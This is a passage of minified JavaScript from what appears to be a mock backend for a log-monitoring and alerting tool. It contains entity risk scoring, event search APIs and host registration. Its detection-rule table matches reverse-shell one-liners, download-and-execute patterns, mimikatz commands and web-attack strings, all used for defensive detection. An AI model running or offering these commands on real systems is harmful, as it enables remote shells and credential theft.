web-02`,{name:`web-02`,importance:`low`,owner:null,note:null}],[`user deploy`,{name:`deploy`,importance:`high`,owner:`Sistemas`,note:null}]]),hi={name:`Ámbar (demo)`,url:null,builtAt:null},gi=[[`203.0.113.`,`NL`],[`198.51.100.`,`DE`],[`192.0.2.`,`US`]];function _i(e){let t=gi.find(([t])=>e.startsWith(t))?.[1]??null;return t===null?{network:/^(?:10|192\.168)\./.test(e)?`private`:`public`,country:null}:{network:`public`,country:t}}var K=(e,t)=>`${e} ${t.toLowerCase()}`;function vi({host:e,entities:t}){return[...(e===null?t.hosts:[e,...t.hosts]).map(e=>({kind:`host`,name:e})),...t.users.filter(e=>!i(e)).map(e=>({kind:`user`,name:e})),...t.ips.map(e=>({kind:`address`,name:e}))]}var yi=(e,t)=>Oe.find(({days:n})=>t-Date.parse(e.lastSeen)<=n*mi)?.share??0;function bi(e,t,n,r){let i=K(t,n);return e.alerts.filter(e=>e.status!==`closed`&&yi(e,r)>0&&vi(e).some(e=>K(e.kind,e.name)===i))}function xi(e,t){let n=new Map;for(let r of e){let e=Fe[r.level]*yi(r,t),i=n.get(r.ruleId),a=i===void 0||e>i.points;n.set(r.ruleId,{ruleId:r.ruleId,ruleTitle:a?r.ruleTitle:i.ruleTitle,level:a?r.level:i.level,points:a?e:i.points,alerts:(i?.alerts??0)+1,lastSeen:i&&i.lastSeen>r.lastSeen?i.lastSeen:r.lastSeen})}return[...n.values()].sort((e,t)=>t.points-e.points)}var Si=({outcome:e,source:t})=>e===`success`&&t!==`nginx_access`;function Ci(e,t,n){let r=K(t,n),i=e.events.filter(e=>t===`host`?K(`host`,e.host)===r:t===`user`&&e.user!==void 0&&Si(e)&&K(`user`,e.user)===r).map(e=>e.ts).sort(),[a,o]=[i[0],i.at(-1)];return a===void 0||o===void 0?null:{first:a,last:o}}function wi(e,t,n,r=Date.now()){let i=bi(e,t,n,r),a=xi(i,r),o=G.get(K(t,n)),s=Ci(e,t,n),c=o?.importance??`normal`,l=a.reduce((e,{points:t})=>e+t,0),u=Math.round(l*Le[c]);return{kind:t,name:o?.name??n,importance:c,owner:o?.owner??null,note:o?.note??null,stated:o!==void 0,knownSince:s?.first??null,lastSeenAt:s?.last??null,isNew:n===`backup2`,points:u,risk:qe(u),openAlerts:i.length,lastAlertAt:i.map(({lastSeen:e})=>e).sort().at(-1)??null,topRule:a[0]?.ruleTitle??null,address:t===`address`?_i(n):null}}function Ti(e,t){let n=[...new Map(vi(t).map(e=>[K(e.kind,e.name),e])).values()].map(({kind:t,name:n})=>wi(e,t,n));return{about:n,countries:n.some(({address:e})=>e?.country)?hi:null}}function Ei(e,t){let n=new Map,r=e=>{n.has(e.toLowerCase())||n.set(e.toLowerCase(),e)};for(let[e,{name:n}]of G)e.startsWith(`${t} `)&&r(n);for(let n of e.events)t===`host`&&r(n.host),t===`user`&&n.user&&Si(n)&&r(n.user);for(let n of e.alerts)for(let e of vi(n))e.kind===t&&t!==`user`&&r(e.name);return[...n.values()].filter(e=>t!==`user`||!i(e)).map(n=>wi(e,t,n)).sort((e,t)=>t.points-e.points||e.name.localeCompare(t.name))}var Di={equipo:`host`,usuario:`user`,direccion:`address`,baja:`low`,alta:`high`,critica:`critical`},Oi=e=>e.trim().toLowerCase().normalize(`NFD`).replace(/\p{Mn}/gu,``),ki=e=>Di[Oi(e)]??Oi(e);function Ai(e){let t=e.split(`
`,1)[0]?.includes(`;`)?`;`:`,`,[n=[],...r]=e.split(/\r?\n/).map(e=>e.split(t)),i=[],a=[];return/^(?:kind|tipo)$/.test(Oi(n[0]??``))?(r.forEach((e,t)=>{if(e.every(e=>e.trim()===``))return;let[n=``,r=``,o=``,s=``,c=``]=e,l=t+2,u=ki(n),d=o.trim()===``?`normal`:ki(o);u!==`host`&&u!==`user`&&u!==`address`?i.push({line:l,code:`kind`,value:n}):d in Le?a.push({kind:u,name:r.trim(),importance:d,owner:s.trim()||null,note:c.trim()||null}):i.push({line:l,code:`importance`,value:o})}),{found:a,problems:i}):(i.push({line:1,code:`no-titles`,value:n.join(`, `).slice(0,80)}),{found:a,problems:i})}function ji(e){return[_.get(`/api/entities`,({request:t})=>{let n=Ae.safeParse(O(t));if(!n.success)return D(n.error);let{kind:r,q:i,show:a,offset:o,limit:s}=n.data,c=e(),l={host:Ei(c,`host`),user:Ei(c,`user`),address:Ei(c,`address`)},u=l[r].filter(({points:e,name:t,owner:n,note:r})=>(a===`all`||e>0)&&(!i||`${t} ${n??``} ${r??``}`.toLowerCase().includes(i.toLowerCase()))),d=e=>l[e].filter(({points:e})=>e>0).length,f={items:u.slice(o,o+s),total:u.length,atRisk:{host:d(`host`),user:d(`user`),address:d(`address`)},full:null,countries:r===`address`?hi:null};return v.json(f)}),_.get(`/api/entities/:kind/:name`,({params:t})=>{let n=Ge.safeParse(t);if(!n.success)return D(n.error);let{kind:r,name:i}=n.data,a=Date.now(),o=bi(e(),r,i,a),s=wi(e(),r,i,a),c={entity:s,reasons:xi(o,a),alerts:o.slice(0,100),countries:s.address?.country?hi:null,threats:r===`address`?di([i]):[]};return v.json(c)}),_.patch(`/api/entities/:kind/:name`,async({params:t,request:n})=>{let r=Ge.safeParse(t);if(!r.success)return D(r.error);let a=Xe.safeParse(await k(n));if(!a.success)return D(a.error);let{kind:o,name:s}=r.data;if(o===`user`&&i(s))return E(400,`Invalid path`);let c=K(o,s),l=G.get(c)??{name:s,importance:`normal`,owner:null,note:null},{importance:u=l.importance,owner:d=l.owner,note:f=l.note}=a.data;return u===`normal`&&d===null&&f===null?G.delete(c):G.set(c,{name:l.name,importance:u,owner:d,note:f}),R({actor:P(),action:`entity.update`,target:s,details:{kind:o,importance:u,owner:d,note:f}}),v.json(wi(e(),o,s))}),_.get(`/api/inventory`,()=>{let e=[...G].map(([e,{name:t,importance:n,owner:r,note:i}])=>[e.split(` `,1)[0],t,n,r??``,i??``].join(`,`));return new v([`kind,name,importance,owner,note`,...e,``].join(`\r
`),{headers:{"Content-Type":`text/csv; charset=utf-8`}})}),_.post(`/api/inventory`,async({request:e})=>{let t=Ye.safeParse(await k(e));if(!t.success)return D(t.error);let{found:n,problems:r}=Ai(t.data.text),i=n.map(({kind:e,name:t})=>G.get(K(e,t))),a=n.filter((e,t)=>{let n=i[t];return n?.importance===e.importance&&n.owner===e.owner&&n.note===e.note}).length,o=i.filter(e=>e===void 0).length,s=t.data.apply&&r.length===0;if(s){for(let{kind:e,...t}of n)G.set(K(e,t.name),t);R({actor:P(),action:`entity.import`,target:null,details:{added:o,changed:n.length-o-a,rows:n.length}})}let c={added:o,changed:n.length-o-a,same:a,wrong:r.length,problems:r,applied:s};return v.json(c)})]}var Mi=e=>e.replaceAll(/[\\^$.*+?()[\]{}|/]/g,`\\$&`),Ni=e=>e.map(e=>typeof e==`string`?Mi(e):e.any===`many`?`.*`:`.`).join(``);function Pi(e,t){let n={source:e.source,host:e.host,category:e.category,action:e.action,outcome:e.outcome,user:e.user,ip:e.srcIp,port:e.srcPort,message:e.message},r=(Object.hasOwn(n,t)?n[t]:void 0)??e.fields[t];return r==null?void 0:String(r)}function Fi(e){let t=e.split(`.`).map(Number);return t.length===4&&t.every(e=>e>=0&&e<=255)?t.reduce((e,t)=>e*256+t,0):void 0}function Ii(e,t){switch(t.kind){case`present`:return!0;case`like`:return RegExp(`^${Ni(t.pattern)}$`,`isu`).test(e);case`compare`:{let n=Number(e);if(Number.isNaN(n))return!1;let{op:r,number:i}=t;return r===`<`?n<i:r===`<=`?n<=i:r===`>`?n>i:n>=i}case`network`:{let[n,r]=[Fi(e),Fi(t.address)];if(n===void 0||r===void 0)return e===t.address;let i=2**(32-t.bits);return Math.floor(n/i)===Math.floor(r/i)}}}function Li(e,t){switch(e.kind){case`everything`:return!0;case`and`:return e.parts.every(e=>Li(e,t));case`or`:return e.parts.some(e=>Li(e,t));case`not`:return!Li(e.part,t);case`field`:{let n=Pi(t,e.field);return n!==void 0&&Ii(n,e.test)}case`text`:{let n=RegExp(`(?:^|[^\\p{L}\\p{N}])${Ni(e.pattern)}`,`isu`);return[t.message,t.host,t.user,t.srcIp,...Object.values(t.fields)].some(e=>e!=null&&n.test(String(e)))}}}var Ri=[{id:`centinela-host-silent`,level:`medium`,title:{en:`A host stopped sending events`,es:`Un host dejó de enviar eventos`},description:{en:`Ámbar has received nothing from this host for longer than its limit. The machine may be off or disconnected, or someone may have stopped or reconfigured its log shipper to hide what they do. Check that the host is up and its shipper running; if the silence is expected (a laptop that comes and goes), set the host to have no limit.`,es:`Ámbar no ha recibido nada de este host durante más tiempo que su límite. La máquina puede estar apagada o desconectada, o alguien pudo detener o cambiar su agente de envío de logs para ocultar lo que hace. Revisa que el host esté encendido y su agente funcionando; si el silencio es normal (una laptop que va y viene), quítale el límite al host.`},techniques:[`T1685`],tactics:[`defense-impairment`]},{id:`centinela-archive-stuck`,level:`medium`,title:{en:`The archive of events is not working`,es:`El archivo de eventos no funciona`},description:{en:`For more than an hour Ámbar has not been able to write the days of events that should leave its database, so they stay in it and it grows. If its disk fills, no more events are stored. The disk of the archive may be full or not mounted, or the server may have lost its permissions on the folder. The Events page says which of them it is, and the log of the server says more.`,es:`Desde hace más de una hora Ámbar no puede escribir los días de eventos que deberían salir de su base de datos, así que se quedan ahí y la base crece. Si su disco se llena, ya no se guarda ningún evento. El disco del archivo puede estar lleno o sin montar, o el servidor pudo perder los permisos sobre la carpeta. La página de Eventos dice cuál es el caso, y el registro del servidor dice más.`},techniques:[],tactics:[]}];function zi(e){return Ri.find(t=>t.id===e)??null}var Bi=6e4,Vi=60,q=(...e)=>({field:null,kind:`contains`,oneOf:e}),J=(...e)=>({field:`CommandLine`,kind:`contains`,oneOf:e}),Hi=(...e)=>({field:`CommandLine`,kind:`contains`,allOf:e}),Ui=(...e)=>({field:`Image`,kind:`ends`,oneOf:e}),Wi=e=>({field:`event.action`,kind:`is`,oneOf:[e]}),Gi={field:`cs-method`,kind:`is`,oneOf:[`GET`]},Ki={"centinela-user-created":{reasons:[Wi(`user_created`)]},"centinela-user-added-to-privileged-group":{reasons:[Wi(`user_added_to_group`)]},"centinela-sudo-user-not-in-sudoers":{reasons:[Wi(`sudo_not_in_sudoers`)]},"centinela-sudo-auth-failure":{reasons:[Wi(`sudo_auth_failure`)]},lnx_shell_susp_commands:{reasons:[{field:null,kind:`pattern`,oneOf:[`*wget *; chmod +x*`]}]},lnx_shell_susp_rev_shells:{reasons:[q(`bash -i >& /dev/tcp/`,`nc -e /bin/sh `)]},lnx_privileged_user_creation:{reasons:[q(`new user`),q(`GID=0,`,`UID=0,`,`GID=10,`,`GID=27,`)]},lnx_file_copy:{reasons:[q(`scp `,`rsync `,`sftp `),q(`@`,`:`)]},web_susp_useragents:{reasons:[{field:`cs-user-agent`,kind:`contains`,oneOf:[`Nikto/`,`sqlmap/`,`gobuster/`,`WPScan v`,`Nmap Scripting Engine`,`zgrab/`]}]},web_sql_injection_in_access_logs:{reasons:[Gi,{field:null,kind:`pattern`,oneOf:[`select%20*%20`]},q(`select%20version()`,`UNION%20ALL%20SELECT`,`UNION%20SELECT`)],exceptions:!0},web_path_traversal_exploitation_attempt:{reasons:[{field:`cs-uri-query`,kind:`contains`,oneOf:[`../../../etc/`,`..%252f..%252f..%252fetc%252f`]}]},web_jndi_exploit:{reasons:[q(`/Basic/Command/Base64/`,`/Basic/ReverseShell/`)]},web_xss_in_access_logs:{reasons:[Gi,q(`=<script>`,`=%3Cscript%3E`,`document.cookie`,` onerror=`)],exceptions:!0},web_win_webshells_in_access_logs:{reasons:[Gi,q(`=whoami`,`=net+user`,`=cmd%20/c%`)]},web_ssti_in_access_logs:{reasons:[Gi,q(`={{`,`=%7B%7B`,"=${")],exceptions:!0},proc_creation_win_office_spawn_exe_from_users_directory:{reasons:[{field:`ParentImage`,kind:`ends`,oneOf:[`\\WINWORD.EXE`,`\\EXCEL.EXE`]},{field:`Image`,kind:`starts`,oneOf:[`C:\\users\\`]},Ui(`.exe`)],exceptions:!0},proc_creation_win_powershell_base64_encoded_cmd:{reasons:[Ui(`\\powershell.exe`),J(` -e`),J(` JAB`,` SUVYI`,` SQBFAFgA`)],exceptions:!0},proc_creation_win_certutil_download:{reasons:[Ui(`\\certutil.exe`),J(`urlcache `,`verifyctl `),J(`http`)]},proc_creation_win_mshta_susp_execution:{reasons:[Ui(`\\mshta.exe`),J(`.jpg`,`.png`,`vbscript`,`.zip`)]},proc_creation_win_rundll32_susp_activity:{reasons:[Hi(`url.dll`,`FileProtocolHandler`)],exceptions:!0},proc_creation_win_hktl_mimikatz_command_line:{reasons:[J(`mimikatz`),J(`sekurlsa::`,`privilege::`)]},proc_creation_win_net_user_add:{reasons:[Ui(`\\net.exe`,`\\net1.exe`),Hi(`user`,`add`)]},proc_creation_win_conhost_legacy_option:{reasons:[{field:`IntegrityLevel`,kind:`is`,oneOf:[`High`,`S-1-16-12288`]},Hi(`conhost.exe`,`0xffffffff`,`-ForceV1`)]}},qi={"centinela-ssh-bruteforce":{counts:`event_count`,limits:[{is:`gte`,number:10}],valueField:null,withinMs:5*Bi,same:[`source.ip`,`host.name`],rules:[`centinela-ssh-auth-failure`]},"centinela-ssh-password-spraying":{counts:`value_count`,limits:[{is:`gte`,number:10}],valueField:`user.name`,withinMs:10*Bi,same:[`source.ip`],rules:[`centinela-ssh-auth-failure`]},"centinela-ssh-bruteforce-success":{counts:`temporal_ordered`,limits:[],valueField:null,withinMs:30*Bi,same:[`source.ip`],rules:[`centinela-ssh-bruteforce`,`centinela-ssh-auth-success`]},"centinela-privileged-account-created":{counts:`temporal_ordered`,limits:[],valueField:null,withinMs:10*Bi,same:[`user.name`,`host.name`],rules:[`centinela-user-created`,`centinela-user-added-to-privileged-group`]},"centinela-web-scanning-burst":{counts:`event_count`,limits:[{is:`gte`,number:50}],valueField:null,withinMs:2*Bi,same:[`source.ip`,`host.name`],rules:[`centinela-web-not-found`]}},Y=e=>e.toLowerCase(),Ji=(e,t)=>e===`pattern`?t.split(`*`).filter(e=>e!==``):[t];function Yi(e,t){let n=t.map(t=>({start:Y(e).indexOf(Y(t)),length:t.length})).sort((e,t)=>e.start-t.start),r=[],i=0,a=t=>{let n=i===0?0:Vi;t-i>144?(n>0&&r.push({text:e.slice(i,i+n),hit:!1}),r.push({cut:t-i-n-Vi}),r.push({text:e.slice(t-Vi,t),hit:!1})):t>i&&r.push({text:e.slice(i,t),hit:!1})};for(let{start:t,length:o}of n)t<i||(a(t),r.push({text:e.slice(t,t+o),hit:!0}),i=t+o);let o=e.length-i;return o>84?r.push({text:e.slice(i,i+Vi),hit:!1},{cut:o-Vi}):o>0&&r.push({text:e.slice(i),hit:!1}),r}function Xi({field:e,kind:t,oneOf:n,allOf:r},i){let a=e===null?i.message:i.fields[e];if(a==null)return null;let o=String(a),s=e=>t===`ends`?Y(o).endsWith(Y(e)):t===`starts`?Y(o).startsWith(Y(e)):t===`is`?Y(o)===Y(e):Ji(t,e).every(e=>Y(o).includes(Y(e))),c=r??n?.filter(s)??[];return c.length===0||!c.every(s)?null:{field:e,from:[],kind:t,wanted:[...c],encoding:null,said:Yi(o,c.flatMap(e=>Ji(t,e)))}}function Zi(e,t,n){let r=n.at(-1);if(!r)return null;let i=qi[e.name??``];if(i)return{...i,type:`correlation`,percentile:null,silence:!1,same:i.same.map(e=>{let t=r.fields[e];return{field:e,value:t==null?null:String(t)}}),rules:i.rules.flatMap(e=>{let n=t.find(t=>t.name===e);return n?[{id:n.id,title:n.title}]:[]})};let a=e.path.split(`/`).at(-1)?.replace(/\.yml$/,``)??``,o=Ki[e.name??``]??Ki[a];if(!o)return null;let s=o.reasons.map(e=>Xi(e,r)).filter(e=>e!==null);return s.length===0?null:{type:`sigma`,eventId:r.id,reasons:s,exceptions:o.exceptions??!1}}var Qi=864e5,$i={"5m":3e5,"1h":36e5,"1d":Qi};function ea(e){return btoa(e).replace(/\+/g,`-`).replace(/\//g,`_`).replace(/=+$/,``)}function ta(e){try{return atob(e.replace(/-/g,`+`).replace(/_/g,`/`))}catch{return}}function na(e){let t=e.to?Date.parse(e.to):Date.now();return{from:e.from?Date.parse(e.from):t-Qi,to:t}}function ra(e,t){let n=Date.parse(e);return n>=t.from&&n<=t.to}function ia(e,t,n,r){let i=0;if(n){let[r=``,a=``]=(ta(n)??``).split(`|`);i=e.findIndex(e=>t(e)<r||t(e)===r&&e.id<a),i===-1&&(i=e.length)}let a=e.slice(i,i+r),o=a[a.length-1];return{items:a,nextCursor:i+r<e.length&&o?ea(`${t(o)}|${o.id}`):null}}var aa=e=>e.toLowerCase();function oa(e,t){let n=na(t),r=Qe(t.q??``);return e.events.filter(e=>ra(e.ts,n)&&(!t.source||e.source===t.source)&&(!t.host||aa(e.host)===aa(t.host))&&(!t.user||e.user===t.user)&&(!t.ip||e.srcIp===t.ip)&&(!t.action||e.action===t.action)&&(!t.outcome||e.outcome===t.outcome)&&(!r.ok||Li(r.search,e)))}function sa(e,t){return ia(oa(e,t),e=>e.ts,t.cursor,t.limit)}function ca(e,t){let n=oa(e,t);return{events:n.length,complete:!0,fields:t.fields.map(e=>{let r=new Map;for(let t of n){let n=Pi(t,e);n!==void 0&&r.set(n,(r.get(n)??0)+1)}let i=[...r].map(([e,t])=>({value:e,events:t}));return i.sort((e,t)=>t.events-e.events||(e.value<t.value?-1:1)),{field:e,events:i.reduce((e,t)=>e+t.events,0),different:i.length,values:i.slice(0,t.limit)}})}}function la(e,t){let n=oa(e,t),r=ma(n.map(e=>e.ts),na(t),t);return{events:n.length,overTime:r}}function ua(e,t){let n=na(t);return ra(e.lastSeen,n)&&(!t.status||t.status.includes(e.status))&&(!t.level||t.level.includes(e.level))&&(!t.ruleId||e.ruleId===t.ruleId)&&(!t.technique||e.techniques.includes(t.technique))&&(!t.host||e.host!==null&&aa(e.host)===aa(t.host))&&(!t.ip||e.entities.ips.includes(t.ip))&&(!t.user||e.entities.users.includes(t.user))}function da(e,t){return ia(e.alerts.filter(e=>ua(e,t)),e=>e.lastSeen,t.cursor,t.limit)}function fa(e,t){let n=e.alerts.find(e=>e.id===t);if(!n)return;let r=(e.alertEvents.get(t)??[]).map(t=>e.events.find(e=>e.id===t)).filter(e=>e!==void 0).slice(0,100),i=n.ruleType===`system`,a=i?null:e.rules.find(e=>e.id===n.ruleId)??null;return{alert:n,rule:a,monitor:i?zi(n.ruleId):null,events:r,why:a===null?null:Zi(a,e.rules,r),...Ti(e,n),threats:di(n.entities.ips)}}function pa(e,t){let n=t.q?aa(t.q):void 0,r=e.rules.filter(e=>(!n||[e.title,e.name??``,e.description??``,e.id,e.path].some(e=>aa(e).includes(n)))&&(!t.level||t.level.includes(e.level))&&(!t.technique||e.techniques.includes(t.technique))&&(!t.origin||e.origin===t.origin)&&(t.supported===void 0||e.supported===t.supported)&&(t.enabled===void 0||e.enabled===t.enabled)&&(t.waiting===void 0||Hr(e)===t.waiting)).map(t=>({...t,matches:e.alerts.filter(e=>e.ruleId===t.id).length,waiting:Hr(t)})),i=t.cursor?Number((ta(t.cursor)??``).replace(/^o:/,``)):0,a=Number.isInteger(i)&&i>0?i:0,o=r.slice(a,a+t.limit),s=a+o.length;return{items:o,nextCursor:s<r.length?ea(`o:${s}`):null}}function ma(e,t,n){let r=$i[n.bucket],i=n.utcOffset*6e4,a=new Map;for(let n of e){let e=Date.parse(n);if(e<t.from||e>t.to)continue;let o=Math.floor((e+i)/r)*r-i;a.set(o,(a.get(o)??0)+1)}return[...a.entries()].sort(([e],[t])=>e-t).map(([e,t])=>({t:new Date(e).toISOString(),count:t}))}function ha(e,t=10){let n=new Map;for(let t of e)t!==void 0&&n.set(t,(n.get(t)??0)+1);return[...n.entries()].sort((e,t)=>t[1]-e[1]||e[0].localeCompare(t[0])).slice(0,t)}function ga(e,t){let n=na(t),r=e.events.filter(e=>ra(e.ts,n)),i=e.alerts.filter(e=>ra(e.lastSeen,n)),a=Object.fromEntries(pe.map(e=>[e,i.filter(t=>t.level===e).length])),o=Object.fromEntries(de.map(e=>[e,i.filter(t=>t.status===e).length])),s=new Map(e.rules.map(e=>[e.id,e]));return{events:r.length,alerts:{total:i.length,byLevel:a,byStatus:o},eventsOverTime:ma(r.map(e=>e.ts),n,t),alertsOverTime:ma(i.map(e=>e.lastSeen),n,t),topSourceIps:ha(r.map(e=>e.srcIp)).map(([e,t])=>({ip:e,count:t})),topUsers:ha(r.map(e=>e.user)).map(([e,t])=>({user:e,count:t})),topRules:ha(i.map(e=>e.ruleId)).map(([e,t])=>{let n=s.get(e);return{ruleId:e,title:n?.title??e,level:n?.level??`informational`,count:t}})}}function _a(e,t){let n=na(t),r=new Map,i=new Map;for(let t of e.rules)if(t.supported&&t.enabled)for(let e of t.techniques)r.set(e,(r.get(e)??0)+1),Hr(t)&&i.set(e,(i.get(e)??0)+1);let a=new Map;for(let t of e.alerts)if(ra(t.lastSeen,n))for(let e of t.techniques)a.set(e,(a.get(e)??0)+1);let o=e=>({id:e.id,name:e.name,url:e.url,rules:r.get(e.id)??0,waiting:i.get(e.id)??0,alerts:a.get(e.id)??0});return{tactics:e.attack.tactics.map(t=>{let n=e.attack.techniques.filter(e=>e.tactics.includes(t.shortname)),i=n.filter(e=>!e.subtechnique).sort((e,t)=>e.name.localeCompare(t.name)).flatMap(e=>[o(e),...n.filter(t=>t.subtechnique&&t.id.startsWith(`${e.id}.`)).filter(e=>r.has(e.id)||a.has(e.id)).sort((e,t)=>e.id.localeCompare(t.id)).map(o)]);return{id:t.id,shortname:t.shortname,name:t.name,techniques:i}})}}var va=36e5,ya=e=>`01930f6e-8a4b-7c2d-9e1f-5ea4c${e.toString(16).padStart(7,`0`)}`,X=[{id:ya(1),name:`Failed sign-ins`,q:`action:ssh_login outcome:failure`,createdBy:A,createdAt:new Date(Date.now()-50*va).toISOString()},{id:ya(2),name:`Web errors without the health check`,q:`sc-status>=500 not "GET /health"`,createdBy:A,createdAt:new Date(Date.now()-3*va).toISOString()}],ba=10;function xa(e){let t=Qe(e??``);if(t.ok)return;let{code:n,position:r}=t.error;return E(400,`Bad Request`,`Invalid query`,[{path:`q`,message:`${te[n]} (character ${r+1})`}])}function Sa(e){let t=(t,n,r)=>_.get(t,({request:t})=>{let i=n.safeParse(O(t));return i.success?xa(i.data.q)??r(e(),i.data):D(i.error)});return[t(`/api/events`,$e,(e,t)=>v.json(sa(e,t))),t(`/api/events/values`,ne,(e,t)=>v.json(ca(e,t))),t(`/api/events/histogram`,c,(e,t)=>v.json(la(e,t))),t(`/api/events/export`,se,(e,t)=>{let{items:n}=sa(e,{...t,limit:200});return new v(n.map(e=>`${JSON.stringify(e)}\n`).join(``),{headers:{"Content-Type":`application/x-ndjson; charset=utf-8`,"Content-Disposition":`attachment; filename="events.ndjson"`}})}),_.get(`/api/events/:id`,({params:t})=>{let n=g.safeParse(t);if(!n.success)return D(n.error);let r=e().events.find(e=>e.id===n.data.id);return r?v.json(r):E(404,`Not Found`,`No such event.`)}),_.get(`/api/searches`,()=>v.json({items:[...X].sort((e,t)=>e.name.toLowerCase()<t.name.toLowerCase()?-1:1)})),_.post(`/api/searches`,async({request:e})=>{let t=u.safeParse(await k(e));if(!t.success)return D(t.error);let n=xa(t.data.q);if(n)return n;let{name:r,q:i}=t.data;if(X.some(e=>e.name.toLowerCase()===r.toLowerCase()))return E(409,`Conflict`,`A saved search with this name exists`);ba+=1;let a={id:ya(ba),name:r,q:i,createdBy:P(),createdAt:new Date().toISOString()};return X=[...X,a],R({actor:P(),action:`search.save`,target:a.id,details:{name:r,q:i}}),v.json(a,{status:201})}),_.delete(`/api/searches/:id`,({params:e})=>{let t=g.safeParse(e);if(!t.success)return D(t.error);let n=X.find(({id:e})=>e===t.data.id);return n?(X=X.filter(({id:e})=>e!==n.id),R({actor:P(),action:`search.delete`,target:n.id,details:{name:n.name,q:n.q}}),new v(null,{status:204})):E(404,`Not Found`,`Saved search not found`)})]}var Ca=6e4;function Z(e){return{sources:[],firstSeenAt:null,lastSeenAt:null,lastEventAt:null,lagSeconds:null,eventsLast24h:0,linesRejected:0,silentAfterSeconds:p,note:null,declared:!1,status:`ok`,...e}}function wa(e=Date.now()){let t=t=>new Date(e-t*Ca).toISOString();return[Z({name:`bastion-01`,sources:[`linux_auth`],firstSeenAt:t(12960),lastSeenAt:t(1),lastEventAt:t(1.05),lagSeconds:3,eventsLast24h:1210}),Z({name:Rn,sources:[`linux_auth`],firstSeenAt:t(43200),lastSeenAt:t(zn),lastEventAt:t(zn+1),lagSeconds:60,declared:!0,note:T(`Standby database`,w.script),status:`silent`}),Z({name:`laptop-07`,sources:[`windows_event`],firstSeenAt:t(28800),lastSeenAt:t(4320),lastEventAt:t(4322),lagSeconds:120,silentAfterSeconds:null,declared:!0,note:`Comes and goes`}),Z({name:`new-host-01`,declared:!0,status:`waiting`}),Z({name:`web-01`,sources:[`linux_auth`,`nginx_access`],firstSeenAt:t(12960),lastSeenAt:t(2),lastEventAt:t(2.2),lagSeconds:12,eventsLast24h:8450,silentAfterSeconds:3600,declared:!0}),Z({name:`WS-0187`,sources:[`windows_event`],firstSeenAt:t(8640),lastSeenAt:t(6),lastEventAt:t(6.5),lagSeconds:30,eventsLast24h:412,linesRejected:3})]}var Ta=wa();function Ea(e,t,n){return v.json({type:`about:blank`,title:t,status:e,detail:n},{status:e,headers:{"Content-Type":`application/problem+json`}})}async function Da(e){try{return await e.json()}catch{return}}function Oa(e,t){let n=d(t);return[`# Fluent Bit configuration for ${e.host.name}, made by Centinela (mock).`,`#    ${n.protect}`,`pipeline:`,`  outputs:`,...e.token.sources.map(t=>[`    - name: http`,`      uri: "/api/ingest?source=${t}&host=${e.host.name}&ack=stored"`,`      header: "Authorization Bearer ${e.secret}"`].join(`
`)),``].join(`
`)}function ka(){return[_.get(`/api/hosts`,()=>N()?v.json({items:[...Ta].sort((e,t)=>e.name.localeCompare(t.name))}):Ea(401,`Unauthorized`,`Sign in to continue`)),_.patch(`/api/hosts/:name`,async({params:e,request:t})=>{if(!N())return Ea(401,`Unauthorized`,`Sign in to continue`);let n=ee.safeParse(e.name),r=ze.safeParse(await Da(t));if(!n.success||!r.success)return Ea(400,`Bad Request`,`Invalid body`);let i=Ta.find(e=>e.name===n.data);return i?(r.data.silentAfterSeconds!==void 0&&(i.silentAfterSeconds=r.data.silentAfterSeconds),r.data.note!==void 0&&(i.note=r.data.note),i.declared=!0,R({actor:P(),action:`host.update`,target:i.name,details:{...r.data}}),v.json(i)):Ea(404,`Not Found`,`Host not found`)}),_.post(`/api/hosts`,async({request:e})=>{if(!N())return Ea(401,`Unauthorized`,`Sign in to continue`);let t=ue.safeParse(await Da(e));if(!t.success)return Ea(400,`Bad Request`,`Invalid body`);let{name:n,system:r,sources:i}=t.data,a=Ta.find(e=>e.name===n);a||(a=Z({name:n,declared:!0,status:`waiting`}),Ta.push(a));let{token:o,secret:s}=jr({label:`host ${n}`.slice(0,100),sources:i,hosts:[n.replace(/[A-Z]+/g,e=>e.toLowerCase())]});R({actor:P(),action:`host.create`,target:n,details:{system:r,sources:i,token:o.id}});let c={host:a,token:o,secret:s},l={...c,config:{filename:`fluent-bit.yaml`,text:Oa(c,r)}};return v.json(l,{status:201})})]}var Aa=864e5,Q=e=>new Date(Date.now()+e*Aa).toISOString(),ja=e=>`01a1c0de-0000-7000-8000-${e.toString(16).padStart(12,`0`)}`,Ma=`0f6a3c1e-7b1d-4c2e-9a10-5d2e3f4a5b04`,Na,Pa=10,Fa=()=>[{id:ja(1),ruleId:null,ruleTitle:null,conditions:[{field:`source.ip`,kind:`network`,values:[`10.20.0.0/28`]}],reason:`Escáner de vulnerabilidades de la oficina: corre cada lunes.`,createdBy:A,createdAt:Q(-27),until:Q(3),state:`active`,endedBy:null,endedAt:null,leftOut:1204,lastLeftOut:Q(-.2)},{id:ja(2),ruleId:Ma,ruleTitle:null,conditions:[{field:`user.name`,kind:`is`,values:[`practicante`]},{field:`sudo.command`,kind:`starts`,values:[`/usr/bin/apt `]}],reason:`Prácticas de administración de sistemas, hasta que acabe el ciclo.`,createdBy:A,createdAt:Q(-10),until:Q(80),state:`active`,endedBy:null,endedAt:null,leftOut:0,lastLeftOut:null},{id:ja(3),ruleId:Ma,ruleTitle:null,conditions:[{field:`host.name`,kind:`is`,values:[`db-01`,`db-02`]}],reason:T(`Mudanza de las bases de datos.`,w.img),createdBy:`ana`,createdAt:Q(-60),until:Q(30),state:`ended`,endedBy:A,endedAt:Q(-20),leftOut:1,lastLeftOut:Q(-21)}],Ia=()=>Na??=Fa(),La=e=>e.split(`.`).reduce((e,t)=>e*256+Number(t),0);function Ra(e,t){let[n=``,r=`32`]=t.split(`/`),i=2**(32-Number(r));return Math.floor(La(e)/i)===Math.floor(La(n)/i)}function za({field:e,kind:t,values:n},r){let i=r.get(e.toLowerCase());return i!==void 0&&n.some(e=>{let n=e.toLowerCase();switch(t){case`is`:return i===n;case`starts`:return i.startsWith(n);case`ends`:return i.endsWith(n);case`contains`:return i.includes(n);case`network`:return Ra(i,n)}})}function Ba(e,t){if(t.ruleType===`correlation`){let e=(t.groupKey??``).split(`,`).map(e=>e.split(`=`));return[new Map(e.map(([e=``,t=``])=>[e,t.toLowerCase()]))]}let n=new Set(e.alertEvents.get(t.id));return e.events.filter(e=>n.has(e.id)).map(({fields:e,host:t,user:n,srcIp:r})=>new Map(Object.entries({"host.name":t,"user.name":n,"source.ip":r,...e}).map(([e,t])=>[e.toLowerCase(),String(t).toLowerCase()])))}function Va(e,t,n){let r=e.alerts.filter(e=>e.ruleType!==`system`&&(t===null||e.ruleId===t)&&e.lastSeen>=Q(-30)),i=r.filter(t=>{let r=Ba(e,t);return 